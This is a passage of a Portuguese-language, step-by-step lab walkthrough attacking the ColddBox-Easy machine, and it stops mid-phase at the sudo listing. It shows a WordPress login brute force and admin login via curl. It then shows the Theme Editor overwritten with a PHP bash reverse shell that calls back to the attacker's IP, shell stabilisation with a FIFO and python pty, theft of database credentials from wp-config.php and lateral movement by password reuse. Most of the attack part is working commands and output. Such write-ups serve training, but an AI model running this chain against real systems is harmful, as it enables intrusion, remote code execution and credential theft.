| `head -5000 arquivo > outro_arquivo` | Pega apenas as primeiras 5000 linhas do arquivo de origem e grava num novo arquivo | Trunca o rockyou.txt (que tem 14+ milhões de linhas) para as 5000 senhas mais frequentes, já que o arquivo vem ordenado por popularidade real de uso |
| `--usernames /tmp/users.txt` | Aponta para o arquivo com a lista de usernames a testar | Em vez de um único `--username`, testamos todos os 3 candidatos de uma vez |
| `--passwords /tmp/rockyou_small.txt` | Aponta para a wordlist de senhas truncada | Evita o tempo de processar o arquivo rockyou completo |

### Saída obtida

```
Performing password attack on Wp Login against 3 user/s

[SUCCESS] - c0ldd / 9876543210

[!] Valid Combinations Found:
 | Username: c0ldd, Password: 9876543210

Requisições feitas: 11365
Tempo decorrido: 00:15:00
```

### O que observar

Encontrou! Usuário `c0ldd`, senha `9876543210` (uma sequência numérica decrescente — um padrão de senha extremamente fraco, comum quando o usuário só quer "preencher o campo" sem pensar). Os outros dois usuários (`hugo`, `philip`) não tiveram senha encontrada nas primeiras 5000 senhas mais comuns — o que não prova que a senha deles seja forte, só que não está entre as mais populares.

O tempo total (`15 minutos` para 3 usuários × 5000 senhas = ~15 mil requisições) mostra por que truncar a wordlist foi uma decisão importante: rodar as 14 milhões de linhas completas do rockyou.txt levaria dias contra um único formulário de login.

### Decisão tomada

Credencial válida obtida: **`c0ldd` / `9876543210`**. Próximo passo: confirmar esse login manualmente e checar o nível de privilégio dessa conta dentro do WordPress.

---

## Fase 6 — Confirmar login e privilégio de administrador

### Hipótese/Objetivo

Ter uma senha válida não garante que a conta seja **administradora** do WordPress — poderia ser uma conta de "assinante" ou "colaborador" com permissões limitadas. Preciso confirmar o nível de acesso antes de decidir qual técnica de exploração usar.

### O que fazer

🖥️ **Na interface (jeito simples):** abrir `http://192.168.147.239/wp-login.php` no Firefox, digitar `c0ldd` / `9876543210` e clicar em "Log In". Depois, tentar acessar `http://192.168.147.239/wp-admin/theme-editor.php` pelo menu lateral esquerdo (Aparência → Editor de Temas).

🤖 **Como eu fiz (headless/script):**

```bash
curl -s -c /tmp/cookies.txt http://192.168.147.239/wp-login.php > /dev/null

curl -s -c /tmp/cookies.txt -b /tmp/cookies.txt -i -X POST http://192.168.147.239/wp-login.php \
  -d "log=c0ldd&pwd=9876543210&wp-submit=Log+In&redirect_to=http%3A%2F%2F192.168.147.239%2Fwp-admin%2F&testcookie=1" \
  | grep -i location
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `curl -s -c /tmp/cookies.txt http://.../wp-login.php` | `-c arquivo` diz ao curl para **salvar** (write) os cookies recebidos nesse arquivo | O WordPress usa um cookie de sessão/nonce que precisa ser mantido entre a requisição que carrega o formulário e a que envia o login |
| `-b /tmp/cookies.txt` (na segunda chamada) | `-b` diz ao curl para **enviar** (send/browse) os cookies salvos anteriormente | Sem isso, o servidor trataria a segunda requisição como uma sessão nova, sem contexto |
| `-i` | Inclui os cabeçalhos de resposta HTTP na saída (normalmente o curl mostra só o corpo) | Precisamos ver o cabeçalho `Location`, que indica para onde o servidor redirecionou após o login |
| `-X POST` | Define explicitamente o método HTTP como `POST` | Formulários de login sempre enviam credenciais via POST, nunca GET (GET ficaria registrado em logs/histórico como texto puro na URL) |
| `-d "log=...&pwd=...&wp-submit=...&redirect_to=...&testcookie=1"` | Envia esses pares campo=valor como corpo da requisição, no formato `application/x-www-form-urlencoded` (o padrão de formulários HTML) | `log` e `pwd` são os nomes reais dos campos de usuário/senha no HTML do `wp-login.php` do WordPress (nomenclatura interna do CMS, não `username`/`password` como se poderia supor) |
| `Log+In` | O espaço em "Log In" foi codificado como `+` | Esse é o formato de codificação de espaços em URLs/formulários (`application/x-www-form-urlencoded`) — alternativa ao `%20` |
| `%3A`, `%2F` | Codificação percentual (*URL encoding*) dos caracteres `:` e `/` dentro do valor de `redirect_to` | Caracteres especiais dentro de um valor de formulário precisam ser codificados para não serem confundidos com separadores da própria URL |
| `\| grep -i location` | Filtra só a linha do cabeçalho de redirecionamento | Verificação rápida de sucesso: login bem-sucedido no WordPress redireciona para `/wp-admin/`; login falho redireciona de volta para `wp-login.php` com um parâmetro de erro |

### Saída obtida

```
Location: /wp-admin/
```

### O que observar

O redirecionamento foi para `/wp-admin/` (o painel administrativo) e **não** de volta para `wp-login.php?error` — essa é a confirmação de que a autenticação funcionou. Se a senha estivesse errada, o WordPress redirecionaria de volta ao formulário com um parâmetro `reauth=1` ou mensagem de erro.

### Decisão tomada

Login confirmado. Agora preciso saber se essa conta tem privilégio de **administrador**, testando acesso a uma página que só admins podem ver: o Editor de Temas.

### O que fazer

```bash
curl -s -b /tmp/cookies.txt http://192.168.147.239/wp-admin/theme-editor.php | grep -oE '<title>[^<]*'
```

### Saída obtida

```
<title>Edit Themes &lsaquo; ColddBox &#8212; WordPress
```

### O que observar

A página carregou normalmente (com seu título real, "Edit Themes"), em vez de redirecionar para uma página de "acesso negado" ou de volta ao login. **Isso confirma que `c0ldd` é administrador** — só administradores têm acesso ao Editor de Temas, porque essa funcionalidade permite editar o código PHP dos arquivos do tema ativo diretamente pelo navegador.

### Decisão tomada

Com acesso de administrador confirmado e ao Editor de Temas especificamente, tenho um vetor de execução remota de código: qualquer PHP que eu escrever num arquivo de tema será executado pelo servidor assim que esse arquivo for acessado via HTTP. Prossigo para montar o payload.

---

## Fase 7 — Execução remota de código via editor de temas

### Conceito, explicado do zero

O WordPress permite que administradores editem, direto pelo navegador, o código-fonte PHP dos arquivos do tema visual ativo (menu **Aparência → Editor de Temas**). Isso existe para customização legítima (ajustar CSS, adicionar uma função no `functions.php`), mas tem uma consequência de segurança óbvia: **qualquer conta de administrador pode reescrever um arquivo PHP inteiro do site**, e o servidor vai executar o que for salvo ali assim que alguém (inclusive o próprio atacante) acessar aquele arquivo pela URL.

O plano:
1. Escolher um arquivo do tema ativo que seja fácil de "disparar" remotamente. Usei `404.php` (a página exibida quando uma URL não existe) — porque para executá-lo basta pedir por qualquer URL que não exista dentro da pasta do tema, e não preciso adivinhar nenhum caminho especial.
2. Sobrescrever o conteúdo desse arquivo com um payload PHP que abre uma conexão de volta para minha máquina (*reverse shell*).
3. Acessar o arquivo pela URL para disparar a execução.

### Passo 1 — Extrair os campos reais do formulário de edição

**Por quê preciso disso primeiro:** o WordPress protege ações sensíveis (como salvar um arquivo) com um token anti-CSRF chamado *nonce* (**n**umber used **once**) — um valor único gerado pelo servidor e embutido no formulário, que precisa ser enviado de volta exatamente como veio. Sem o nonce correto, o servidor rejeita a submissão mesmo que os cookies de sessão estejam corretos. Além disso, preciso confirmar os **nomes reais dos campos** do formulário — podem não ser óbvios (regra geral: nunca supor nome de campo, sempre inspecionar o HTML).

```bash
curl -s -b /tmp/cookies.txt "http://192.168.147.239/wp-admin/theme-editor.php?file=404.php&theme=twentyfifteen" -o /tmp/theme_edit.html
grep -oE '<input[^>]*name="[^"]*"[^>]*>' /tmp/theme_edit.html
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `?file=404.php&theme=twentyfifteen` | Parâmetros de URL (query string) que dizem ao Editor de Temas qual arquivo abrir e de qual tema | Preciso abrir especificamente o `404.php` do tema ativo (`twentyfifteen`, confirmado pelo `whatweb` na Fase 2) |
| `-o /tmp/theme_edit.html` | Salva o corpo da resposta num arquivo em vez de exibir no terminal | O HTML é grande; quero processar com `grep` depois, não ler tudo manualmente |
| `grep -oE '<input[^>]*name="[^"]*"[^>]*>'` | `-o` mostra só a parte do texto que **casou** com o padrão (não a linha inteira); a regex procura por tags `<input ...name="...">` | Extrair rapidamente todos os campos de formulário sem abrir o HTML num editor de texto |

### Saída obtida

```
<input type="hidden" id="_wpnonce" name="_wpnonce" value="75d3e20f42" />
<input type="hidden" name="_wp_http_referer" value="/wp-admin/theme-editor.php?file=404.php&amp;theme=twentyfifteen" />
<input type="hidden" name="action" value="update" />
<input type="hidden" name="file" value="404.php" />
<input type="hidden" name="theme" value="twentyfifteen" />
```

E, procurando pela área de texto (`textarea`) que contém o código do arquivo:

```
<textarea cols="70" rows="30" name="newcontent" id="newcontent" ...>
```

### O que observar

Agora tenho todos os nomes reais de campo que o formulário espera: `_wpnonce` (o token de 75d3e20f42 — **esse valor muda a cada carregamento da página, não é reutilizável entre sessões**), `_wp_http_referer`, `action=update`, `file=404.php`, `theme=twentyfifteen`, e o campo de conteúdo em si: `newcontent`.

### Decisão tomada

Tenho todos os campos necessários. Vou montar o payload PHP e enviá-lo nesse formulário.

### Passo 2 — Montar o payload de reverse shell

**Conceito de reverse shell:** em vez de eu tentar me conectar diretamente ao alvo para rodar comandos (o que exigiria uma porta de serviço aberta e vulnerável no alvo), a ideia é fazer o **alvo se conectar até mim**. Eu abro um "ouvinte" (listener) numa porta da minha máquina; o código malicioso no alvo executa um comando que abre uma conexão TCP de saída até meu IP:porta; uma vez conectados, o que eu digito do meu lado vira comando executado no alvo, e a saída desse comando volta para minha tela. Isso funciona mesmo quando o alvo está atrás de um firewall que só bloqueia conexões de entrada (a maioria dos firewalls é mais permissiva com conexões de saída).

```bash
ip route get 192.168.147.239
```

### Saída obtida

```
192.168.147.239 via 192.168.45.254 dev tun0 src 192.168.45.154 uid 1000
```

### O que observar

Esse comando responde à pergunta "por qual interface de rede o meu tráfego para o alvo realmente sai?" — a resposta é `tun0` (a interface da VPN), com meu IP de origem `192.168.45.154`. **Esse é exatamente o IP que preciso colocar no payload como destino da conexão reversa** — se eu colocasse por engano o IP de uma interface Wi-Fi/Ethernet local, o alvo tentaria se conectar num endereço que ele não alcança, e a shell nunca chegaria.

### O que fazer

Primeiro, inicio o "ouvinte" na minha máquina, que ficará esperando a conexão de volta:

```bash
nc -lnvp 4444
```

**Objetivo:** o `nc` (netcat) é um utilitário de rede genérico, muitas vezes chamado de "canivete suíço de TCP/IP". Aqui, uso o modo de escuta para abrir uma porta e aguardar uma conexão de entrada.

| Parâmetro | O que faz |
|---|---|
| `-l` | Modo *listen* (escuta) — em vez de se conectar a algum lugar, o `nc` fica esperando alguém se conectar nele |
| `-n` | Não resolve DNS/nomes de host — só trabalha com IPs numéricos, mais rápido |
| `-v` | Modo *verbose* — mostra mensagens de status (ex: "listening on...", "connect to...") |
| `-p 4444` | Define a porta local em que vai escutar (4444 é uma escolha arbitrária, só precisa estar livre e não bloqueada) |

Depois, monto e envio o payload PHP através do formulário do Editor de Temas:

```bash
PAYLOAD='<?php exec("/bin/bash -c '"'"'bash -i >& /dev/tcp/192.168.45.154/4444 0>&1'"'"'"); ?>'

curl -s -b /tmp/cookies.txt "http://192.168.147.239/wp-admin/theme-editor.php" \
  --data-urlencode "newcontent=$PAYLOAD" \
  --data-urlencode "_wpnonce=75d3e20f42" \
  --data-urlencode "_wp_http_referer=/wp-admin/theme-editor.php?file=404.php&theme=twentyfifteen" \
  --data-urlencode "action=update" \
  --data-urlencode "file=404.php" \
  --data-urlencode "theme=twentyfifteen" \
  --data-urlencode "submit=Update File" -i
```

### Como o comando foi montado

**Sobre o truque de aspas em `PAYLOAD='<?php exec("/bin/bash -c '"'"'bash -i ...'"'"'"); ?>'`:** dentro de aspas simples (`'...'`) o shell Bash não interpreta absolutamente nada, nem outra aspa simples — por isso, para incluir um caractere de aspa simples **literal** dentro de uma string já delimitada por aspas simples, usa-se o truque `'"'"'`: isso fecha a aspa simples aberta (`'`), abre e fecha imediatamente uma string entre aspas duplas contendo só um caractere de aspa simples (`"'"`), e reabre a aspa simples para continuar (`'`). O resultado, depois de todo o shell processar essa sintaxe, é a string PHP final:

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.45.154/4444 0>&1'"); ?>
```

| Parte do PHP final | O que faz |
|---|---|
| `<?php ... ?>` | Delimitadores que dizem ao interpretador PHP onde começa e termina o código a ser executado (fora disso, o Apache trataria como HTML puro) |
| `exec("...")` | Função PHP que executa um comando do sistema operacional e descarta a saída (usamos porque só precisamos que o comando *rode*, não que ele retorne texto pela página) |
| `/bin/bash -c '...'` | Invoca o interpretador Bash e pede para executar a string entre aspas simples como um comando | Necessário porque o redirecionamento `/dev/tcp/...` usado a seguir é uma funcionalidade **interna do Bash**, não um programa externo — sem passar por `bash -c`, o `exec()` do PHP tentaria (e falharia) rodar isso como um binário separado |
| `bash -i` | Inicia uma **nova** instância do Bash em modo **i**nterativo (mostra prompt, aceita comandos digitados) | É essa instância interativa que vou controlar remotamente pelo listener |
| `>& /dev/tcp/192.168.45.154/4444` | `/dev/tcp/IP/PORTA` é um recurso especial do Bash que, ao ser referenciado, abre uma conexão TCP com aquele IP:porta como se fosse um arquivo; `>&` redireciona tanto a saída padrão quanto os erros para esse "arquivo" (ou seja, para a conexão de rede) | É o mecanismo que envia tudo que o bash imprimir (incluindo prompt e resultado de comandos) para minha máquina através da rede |
| `0>&1` | Redireciona a entrada padrão (descritor `0`) para o mesmo lugar da saída padrão (descritor `1`) | Faz o bash **ler comandos** também a partir da mesma conexão de rede — sem isso, eu veria a saída mas não conseguiria enviar comandos de volta |

**Sobre os campos `--data-urlencode`:**

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `--data-urlencode "campo=valor"` | Envia o par campo=valor no corpo da requisição POST, e **codifica automaticamente** caracteres especiais (como `<`, `>`, `"`, espaços, `&`) para o formato seguro de URL | O payload PHP tem várias aspas e símbolos que quebrariam a requisição se enviados sem codificação — usar `--data-urlencode` em vez de `-d` evita ter que codificar manualmente cada caractere |
| `newcontent=$PAYLOAD` | Envia o código PHP como o novo conteúdo do arquivo `404.php` | É o campo que o WordPress lê para saber o que gravar no arquivo |
| `_wpnonce=75d3e20f42` | Envia o token anti-CSRF extraído no passo anterior | Sem o nonce correto, o WordPress rejeita a submissão mesmo com cookies válidos |
| `action=update`, `file=404.php`, `theme=twentyfifteen` | Repete os campos ocultos extraídos do formulário original | O servidor precisa saber que a ação é "salvar" (`update`), em qual arquivo (`404.php`) e de qual tema (`twentyfifteen`) |
| `-i` | Mostra os cabeçalhos de resposta | Preciso ver o cabeçalho `Location` para confirmar sucesso |

> ⚠️ **Este comando sobrescreve permanentemente o arquivo `404.php` do tema ativo no alvo.** Em um pentest real (fora de lab), isso seria uma ação destrutiva que precisa de autorização explícita e, idealmente, backup do conteúdo original antes da alteração.

### Saída obtida

```
HTTP/1.1 302 Found
Location: theme-editor.php?file=404.php&theme=twentyfifteen&scrollto=0&updated=true
```

### O que observar

O parâmetro `updated=true` na URL de redirecionamento é a confirmação visual/textual de que o WordPress aceitou e salvou o novo conteúdo do arquivo — sem erro de nonce, sem erro de permissão.

### Decisão tomada

Payload gravado com sucesso no servidor. Falta apenas **disparar** a execução, acessando o arquivo pela URL pública (não autenticada) do tema.

### O que fazer

Primeiro, garanto que o listener (`nc`) já está rodando e esperando. Depois, disparo o payload:

```bash
curl -s http://192.168.147.239/wp-content/themes/twentyfifteen/404.php -o /dev/null
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `http://.../wp-content/themes/twentyfifteen/404.php` | Caminho público padrão de qualquer tema no WordPress: `wp-content/themes/<nome-do-tema>/<arquivo>` | Essa é a estrutura de pastas fixa do WordPress — todo tema instalado fica nesse caminho, então não precisei descobrir nada por força bruta aqui |
| `-o /dev/null` | Descarta o corpo da resposta | Não me importa o HTML retornado (provavelmente a página de erro 404 renderizada, já que o PHP não gera saída visível) — o que importa é que o **servidor execute** o código ao processar o arquivo |

> ⚠️ **Este é um payload executado no alvo — a requisição HTTP acima é o "gatilho" remoto, mas o comando de shell reversa (`bash -i >& /dev/tcp/...`) roda dentro do processo do Apache no servidor `192.168.147.239`, não na minha máquina.**

### Saída obtida (no terminal do listener `nc`)

```
listening on [any] 4444 ...
connect to [192.168.45.154] from (UNKNOWN) [192.168.147.239] 41872
bash: cannot set terminal process group (1390): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ColddBox-Easy:/var/www/html/wp-content/themes/twentyfifteen$
```

### O que observar

A linha `connect to [192.168.45.154] from ... [192.168.147.239]` confirma que o alvo se conectou de volta — a shell reversa funcionou. As duas mensagens de erro (`cannot set terminal process group` e `no job control in this shell`) são **normais e esperadas** nesse tipo de shell — elas aparecem porque essa é uma shell "crua" (sem um terminal pseudo-TTY completo alocado), e serão resolvidas na próxima fase.

O prompt `www-data@ColddBox-Easy:...` confirma que estou executando comandos como o usuário `www-data` — o usuário de baixo privilégio sob o qual o Apache roda (nunca root, por padrão de segurança do próprio servidor web).

### Decisão tomada

Shell obtida como `www-data`. Preciso estabilizá-la (torná-la utilizável para comandos interativos como `sudo -l` e `su`) antes de continuar a enumeração.

---

## Fase 8 — Recebendo e estabilizando a shell reversa

### Conceito, explicado do zero

Uma shell reversa "crua" (a que recebemos na Fase 7) tem duas limitações sérias:
1. **Não é um TTY de verdade** — um TTY (*teletypewriter*, terminologia histórica para "terminal") é a camada que dá suporte a recursos como apagar caracteres com backspace, usar setas para navegar histórico, rodar editores de texto interativos (`vim`, `nano`), e — crucial para nós — é o que comandos como `sudo` e `su` exigem para pedir senha com segurança (eles se recusam a rodar sem um terminal controlador, por design, para não expor a senha em texto puro num pipe).
2. **Automatizar o envio de comandos para dentro dela é menos trivial do que parece** — se eu simplesmente colocar o `nc` em segundo plano (background) num terminal, não tenho como "digitar" novos comandos para dentro dele depois, porque a entrada padrão (stdin) dele já ficou associada ao terminal de onde ele foi iniciado.

### 🖥️ Na interface (jeito simples)

Se você estiver seguindo isso na GUI do Kali, é muito mais simples: basta abrir um terminal, rodar `nc -lnvp 4444`, deixá-lo aberto, disparar o payload da Fase 7 em outra aba/terminal, e **digitar diretamente** na mesma janela onde o `nc` está rodando — não há nenhum truque de automação necessário, você já está "dentro" da shell reversa interagindo normalmente.

### 🤖 Como eu fiz (headless/script) — o problema real e a solução

Como estou automatizando via script (sem um terminal interativo de verdade para digitar ao vivo), a primeira abordagem que tentei foi simplesmente rodar o `nc` em segundo plano redirecionando sua saída para um arquivo de log:

```bash
nc -lnvp 4444 > /tmp/nc_output.log 2>&1 &
disown
```

Isso captura a saída perfeitamente (dá para ler o arquivo de log), **mas não permite enviar novos comandos** para dentro da shell depois, porque a entrada do `nc` continua vinculada ao terminal original, e cada nova chamada de script que eu faço é um processo de shell completamente novo (sem memória do anterior).

**A solução: um FIFO (named pipe) mantido aberto por um leitor persistente.**

Um FIFO (*First In, First Out*, também chamado de *named pipe* ou "pipe nomeado") é um tipo especial de arquivo que não guarda dados em disco — ele apenas conecta quem escreve nele com quem lê dele, em tempo real, como um cano. Diferente do pipe comum (`|`), que só existe durante a vida de um único comando, um FIFO é um arquivo persistente no sistema de arquivos, que pode ser escrito e lido por processos diferentes, em momentos diferentes.

**Por que `cat fifo | nc` não funciona bem:** minha primeira tentativa foi `cat /tmp/fifo_in | nc -lnvp 4444`. O problema: assim que **qualquer** processo que escreveu no FIFO fecha sua conexão de escrita, o `cat` recebe um EOF (*end of file*, sinal de "não há mais dados") e **encerra** — e, com ele encerrado, o `nc` perde sua entrada e para de repassar novos comandos, mesmo que a conexão de rede com o alvo continue viva.

**Por que `tail -f fifo | nc` resolve isso:** o comando `tail -f` (*follow*) foi feito para **nunca considerar um EOF como fim de arquivo** — ele fica bloqueado esperando por *novos* dados indefinidamente, mesmo que não haja nenhum escritor no momento. Isso significa que múltiplos comandos `echo "comando" > /tmp/fifo_in`, cada um abrindo e fechando o FIFO rapidamente, não derrubam o `tail`, que continua repassando tudo para o `nc` sem nunca "desistir".

### O que fazer

```bash
rm -f /tmp/fifo_in
mkfifo /tmp/fifo_in
tail -f /tmp/fifo_in | nc -lnvp 4444 > /tmp/nc_output.log 2>&1
```
*(rodado em segundo plano gerenciado, para persistir entre chamadas de comando)*

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `rm -f /tmp/fifo_in` | Remove o arquivo se ele já existir, sem erro caso não exista (`-f` = *force*, ignora "arquivo não encontrado") | Garante um estado limpo antes de recriar o FIFO |
| `mkfifo /tmp/fifo_in` | Cria o arquivo especial do tipo FIFO no caminho indicado | É o "cano" que vou usar para enviar comandos |
| `tail -f /tmp/fifo_in` | Lê continuamente qualquer coisa escrita no FIFO, sem nunca encerrar por EOF | Explicado acima — é o que mantém a "ponte" viva |
| `\| nc -lnvp 4444` | Encaminha tudo que o `tail -f` lê como **entrada** do `nc`, que por sua vez envia isso pela conexão TCP para o alvo | É como os comandos que eu escrever no FIFO chegam até a shell do `www-data` no alvo |
| `> /tmp/nc_output.log 2>&1` | Redireciona a saída padrão do `nc` (o que a shell do alvo responde) para um arquivo de log; `2>&1` também redireciona a saída de erro para o mesmo lugar | Preciso conseguir **ler** as respostas depois, em chamadas de comando separadas |

### Disparando novamente o payload e enviando o primeiro comando de teste

```bash
curl -s http://192.168.147.239/wp-content/themes/twentyfifteen/404.php -o /dev/null
sleep 3
echo "id" > /tmp/fifo_in
sleep 1
cat /tmp/nc_output.log
```

### Saída obtida

```
listening on [any] 4444 ...
connect to [192.168.45.154] from (UNKNOWN) [192.168.147.239] 41876
bash: cannot set terminal process group (1390): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ColddBox-Easy:/var/www/html/wp-content/themes/twentyfifteen$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@ColddBox-Easy:/var/www/html/wp-content/themes/twentyfifteen$
```

### O que observar

O comando `id`, escrito no FIFO pelo meu lado, apareceu ecoado no log **e foi executado** no alvo, retornando `uid=33(www-data)` — confirma que o canal de duas vias está funcionando: recebo saída E consigo enviar comandos, de forma persistente entre chamadas separadas.

### Decisão tomada

Canal de shell interativo funcionando. Sigo para a enumeração pós-exploração padrão.

---

## Fase 9 — Enumeração pós-exploração e o obstáculo do `sudo -l`

### Hipótese/Objetivo

**Regra prática de qualquer pós-exploração:** o primeiro comando a rodar assim que se ganha uma shell é `sudo -l` — ele lista o que o usuário atual pode executar como outro usuário (tipicamente root) via `sudo`, e é o caminho de escalação mais rápido quando existe (não depende de vulnerabilidade de kernel nem de binário SUID malconfigurado, só de uma regra no arquivo `/etc/sudoers`).

### O que fazer

```bash
echo "sudo -l" > /tmp/fifo_in
```

### Saída obtida

```
www-data@ColddBox-Easy:/var/www/html/wp-content/themes/twentyfifteen$ sudo -l
sudo: no tty present and no askpass program specified
```

### O que observar

O `sudo` **recusou-se a rodar**, com a mensagem "no tty present". Isso não é uma falha de permissão — é uma proteção interna do próprio `sudo`: por padrão, ele exige um terminal controlador (TTY) de verdade para eventualmente pedir senha de forma seletiva. Nossa shell reversa, herdada de um processo PHP do Apache (que nunca teve um terminal), não tem essa camada.

### Decisão tomada

Preciso "promover" essa shell crua para uma com PTY (*pseudo-teletype*, um terminal virtual completo) antes de repetir o `sudo -l`. A técnica padrão é usar o módulo `pty` do Python, disponível em praticamente qualquer instalação Linux moderna com Python 3.

### O que fazer

```bash
printf "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'\n" > /tmp/fifo_in
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `printf "...\n"` | Como `echo`, mas com controle mais explícito sobre a formatação — aqui uso para poder escapar aspas duplas dentro da string sem ambiguidade | Preciso enviar uma linha de Python que já contém aspas duplas dentro dela |
| `python3 -c '...'` | Executa o código Python passado como string diretamente na linha de comando, sem precisar de um arquivo `.py` | Comando rápido de uma linha só |
| `import pty` | Importa o módulo padrão do Python que dá acesso a criação de pseudo-terminais | É a biblioteca que faz o trabalho pesado de alocar um PTY de verdade |
| `pty.spawn("/bin/bash")` | Cria um novo par de PTY (mestre/escravo) e executa `/bin/bash` conectado a ele, herdando as capacidades de terminal completo | Esse novo Bash, ao contrário do original, é reconhecido pelo `sudo` como tendo um terminal controlador válido |

### Saída obtida (repetindo `sudo -l` após o pty.spawn)

```
www-data@ColddBox-Easy:.../twentyfifteen$ python3 -c 'import pty;pty.spawn("/bin/bash")'
www-data@ColddBox-Easy:.../twentyfifteen$ sudo -l
[sudo] password for www-data:
```

### O que observar

Agora o `sudo` aceita processar o comando — em vez de recusar por falta de TTY, ele está **pedindo senha**. Isso confirma que o PTY funcionou. Só que não tenho a senha de `www-data` (esse usuário não tem senha própria conhecida — é um usuário de serviço, normalmente sem senha configurada para login interativo).

### Decisão tomada

Cancelo esse prompt (via `Ctrl+C`, caractere ASCII `0x03`) e busco outra fonte de credencial: como este é um site WordPress, o arquivo `wp-config.php` (que já sei que existe, da Fase 2) guarda a senha do banco de dados MySQL em texto puro — e como `www-data` (o Apache) tem permissão de leitura sobre ele, posso lê-lo agora que tenho shell no sistema de arquivos.

### O que fazer

```bash
printf '\x03' > /tmp/fifo_in
printf "cat /var/www/html/wp-config.php | grep -iE 'DB_|AUTH_KEY' | head -10\n" > /tmp/fifo_in
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `printf '\x03'` | Envia o byte `0x03` — o código de controle correspondente a `Ctrl+C` (interrupção de sinal `SIGINT`) | Cancela o prompt de senha do `sudo` que ficaria esperando indefinidamente |
| `cat arquivo \| grep -iE 'DB_\|AUTH_KEY'` | Lê o arquivo inteiro e filtra só as linhas contendo `DB_` (prefixo de todas as constantes de conexão do banco no WordPress: `DB_NAME`, `DB_USER`, `DB_PASSWORD`, `DB_HOST`) ou `AUTH_KEY` | Evita mostrar o arquivo inteiro (que tem chaves de criptografia longas e irrelevantes aqui) — foco só nas credenciais |
| `\| head -10` | Limita a saída às primeiras 10 linhas do resultado filtrado | Segurança extra contra saída muito longa |

### Saída obtida

```
define('DB_NAME', 'colddbox');
define('DB_USER', 'c0ldd');
define('DB_PASSWORD', 'cybersecurity');
define('DB_HOST', 'localhost');
```

### O que observar

Uma nova credencial: usuário de banco `c0ldd`, senha `cybersecurity`. **Isso é uma credencial de banco de dados MySQL — não necessariamente uma senha de login do sistema operacional.** Mas é extremamente comum que usuários reutilizem a mesma senha em múltiplos lugares (banco de dados, e-mail, login do Linux). Vale a pena testar esse reuso.

### Decisão tomada

Verificar quais usuários do sistema operacional existem (com shell de login válido) para saber contra quem testar esse possível reuso de senha.

---

## Fase 10 — Movimento lateral: reuso de credencial do banco de dados

### O que fazer

```bash
printf "cat /etc/passwd | grep -v nologin | grep -v false\n" > /tmp/fifo_in
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `cat /etc/passwd` | Lista todas as contas do sistema (uma por linha, campos separados por `:`) | É o arquivo padrão do Linux com metadados de todos os usuários (não as senhas — essas ficam em `/etc/shadow`, ilegível para não-root) |
| `\| grep -v nologin` | `-v` inverte o filtro — mostra as linhas que **não** contêm "nologin" | Contas de serviço (como `www-data`, `bin`, `daemon`) normalmente têm `/usr/sbin/nologin` como shell, indicando que não podem logar interativamente — queremos excluí-las |
| `\| grep -v false` | Mesma lógica, excluindo contas com shell `/bin/false` | Outra forma comum de "desabilitar login" de uma conta de serviço |

### Saída obtida

```
root:x:0:0:root:/root:/bin/bash
sync:x:4:65534:sync:/bin:/bin/sync
c0ldd:x:1000:1000:c0ldd,,,:/home/c0ldd:/bin/bash
```

### O que observar

Depois de filtrar as contas de serviço, sobram só duas com shell de login real: `root` (sempre existe) e **`c0ldd`** — coincidentemente (ou não!) o mesmo username que já usamos para o login no WordPress. É extremamente comum, em ambientes reais e em labs, que a mesma pessoa administre tanto o WordPress quanto o servidor Linux, e reutilize senha entre os dois.

### Decisão tomada

Testar login como `c0ldd` no sistema operacional usando a senha do banco de dados (`cybersecurity`) encontrada na Fase 9.

### O que fazer

```bash
printf "su c0ldd\n" > /tmp/fifo_in
sleep 2
printf "cybersecurity\n" > /tmp/fifo_in
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `su c0ldd` | *Substitute user* — troca o usuário da sessão atual para `c0ldd`, pedindo a senha dele | Diferente de `sudo`, o `su` autentica com a senha do usuário **de destino**, não do usuário atual |
| `sleep 2` entre os dois comandos | Pausa de 2 segundos | Preciso esperar o prompt "Password:" aparecer no alvo antes de enviar a senha — sem essa pausa, a senha poderia ser enviada cedo demais e ser interpretada como parte do comando anterior |
| segunda chamada `printf "cybersecurity\n" > /tmp/fifo_in` | Envia a senha como se estivesse sendo digitada no prompt interativo | É a resposta ao prompt `Password:` do `su` |

> ⚠️ Enviar uma senha em texto puro por um canal automatizado como este é aceitável em um ambiente de lab controlado; em um pentest real, prefira métodos que minimizem exposição da credencial em logs/histórico de shell.

### Saída obtida

```
www-data@ColddBox-Easy:.../twentyfifteen$ su c0ldd
Password:
c0ldd@ColddBox-Easy:.../twentyfifteen$
```

### O que observar

O prompt mudou de `www-data@...` para `c0ldd@...` **sem** mensagem de erro de senha incorreta — confirma que o reuso de senha funcionou. Essa é uma técnica de **movimento lateral** (mover-se de uma conta/contexto de acesso para outro dentro do mesmo alvo, sem precisar de um novo exploit).

### Decisão tomada

Agora autenticado como `c0ldd` (usuário real do sistema, não mais o `www-data` de serviço). Repito o `sudo -l`, já que agora tenho a senha real desse usuário.

### O que fazer

```bash
printf "id\n" > /tmp/fifo_in
printf "sudo -l\n" > /tmp/fifo_in
sleep 2
printf "cybersecurity\n" > /tmp/fifo_in
```

### Saída obtida

```
uid=1000(c0ldd) gid=1000(c0ldd) grupos=1000(c0ldd),4(adm),24(cdrom),30(dip),46(plugdev),110(lxd),115(lpadmin),116(sambashare)
c0ldd@ColddBox-Easy:.../twentyfifteen$ sudo -l
[sudo] password for c0ldd:
Coincidiendo entradas por defecto para c0ldd en ColddBox-Easy:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin

El usuario c0ldd puede ejecutar los siguientes comandos en ColddBox-Easy:
    (root) /usr/bin/vim
    (root) /bin/chmod
    (root) /usr/bin/ftp
```

### O que observar

